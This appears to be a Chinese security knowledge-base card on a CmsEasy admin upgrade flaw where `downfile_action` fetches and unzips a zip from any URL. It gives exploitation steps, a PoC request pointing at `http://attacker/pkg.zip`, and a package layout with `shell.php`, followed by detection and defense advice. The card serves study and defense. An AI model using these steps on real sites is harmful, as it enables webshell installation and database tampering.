---
id: web-php-rce-cmseasy-update-admin-downfile-unzip-webshell
title: CmsEasy 后台 update_admin downfile_action 任意 URL 下载压缩包并解压：升级包内文件落 Web 目录写 WebShell
type: scenario
domain: web
path: web/php/rce
technique: cms-update-package-download-unzip
tags:
- web
- php
- cmseasy
- rce
- arbitrary-file-download
- zip
- webshell
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-17'
verification:
  verified_by: verifier-V880
  verified_at: '2026-11-17T00:44:30+08:00'
  notes: 已对照原文正文核对（本篇0张本地图片，正文截图均为外链OSS未下载）；update_admin.php downfile_action 可控url任意下载压缩包并解压、包内upgrade/upgrade.sql破坏数据库、可写入木马并'成功写入'均与原文一致；未验证点：具体HTTP请求参数形态（action=等为示意）、恶意包结构与落盘路径细节在缺失的外链图中；原文无受影响版本
url: /docs/web/php/rce/web-php-rce-cmseasy-update-admin-downfile-unzip-webshell/
draft: false
kb_aliases:
- CmsEasy downfile_action 任意下载
- CmsEasy 升级包 getshell
- 后台任意 URL 下载解压写马
---

## 一句话结论

CmsEasy 后台 `update_admin.php` 的 `downfile_action` 接受用户可控的 `url` 参数，从任意服务器下载压缩包并解压；攻击者把含 `upgrade/upgrade.sql`（升级 SQL）与 WebShell 文件的压缩包放在自控服务器上，让目标下载解压，即可写入任意文件/木马并获得 RCE。

## 原理

- 后台升级功能需要从远端获取升级包，`downfile_action` 未对 `url` 做域名/来源白名单，也未校验下载内容，直接下载并以压缩包形式解压到站点目录。
- 升级包的目录结构（如 `upgrade/upgrade.sql`）由包内路径决定，解压逻辑按包内相对路径落盘；攻击者可在包中放入 web 可访问路径下的 `.php` 文件，解压后即成为 WebShell。
- `upgrade.sql` 会在升级流程中被执行，可向数据库写入/修改任意数据（文章指出可借此破坏或篡改数据库信息），与 WebShell 写入共同构成后台到 RCE 的路径。
- 该功能仅后台管理员可用；管理员入口可先由前台 SQL 注入获取凭证后进入。

## 触发条件

- 拥有 CmsEasy 后台管理员会话（升级/更新菜单可访问）。
- 目标服务器能出网访问攻击者服务器上的压缩包 URL。
- 升级解压逻辑按包内路径落盘，且 Web 目录内允许写入/执行 PHP。

## 利用步骤

1. 在自控服务器准备恶意升级压缩包：包含 `upgrade/upgrade.sql`（可选，用于执行自定义 SQL）以及在 Web 根目录可访问路径下的 PHP WebShell（如 `shell.php`）。
2. 登录后台，进入升级/更新功能，抓取 `update_admin.php` 的 `downfile_action` 请求。
3. 把 `url` 参数改为压缩包地址（如 `http://attacker/pkg.zip`），提交。
4. 目标下载并解压后，访问 WebShell 路径确认执行；若包内含升级 SQL，则检查数据库是否按 SQL 内容被修改。

## PoC

无完整 HTTP 报文（原文关键请求与包结构在未随文下载的外链截图中）。核心请求形态：

```http
POST /admin/update_admin.php?action=downfile_action HTTP/1.1
Host: target
Cookie: <管理员会话>

url=http://attacker/pkg.zip
```

恶意包结构示意：

```text
pkg.zip
├── upgrade/upgrade.sql     # 升级时执行的 SQL
└── shell.php               # 解压到站点目录的 WebShell
```

## 变体与关联

- 同族：ClassCMS downloadClass 任意 URL 下载 ZIP、极致CMS 插件更新任意下载解压、迅睿CMS 联动菜单导入 ZIP，均为「后台可控 URL 下载压缩包 → 解压落 WebShell」。
- 与 zip-slip 卡的区别：本场景不依赖路径穿越，而是升级包结构与落盘目录本身允许写入 Web 目录。
- 与本篇 crossall execsql SQLi 组合：SQLi 取管理员 MD5 → 破解登录后台 → 本手法 getshell。
- 边界：目标不出网、下载域名有白名单、解压前校验签名或落盘目录不可执行时失效。

## 检测与防御

- 升级包来源固定为官方域名并做 HTTPS+签名校验；`url` 参数禁止客户端可控。
- 解压时校验包内路径（拒绝绝对路径与 `../`），解压到非 Web 可执行目录，校验文件类型。
- 检测：后台升级请求中的外站 URL、下载后可执行文件的新增、`upgrade.sql` 内容异常；对 Web 目录新增 PHP 文件告警。
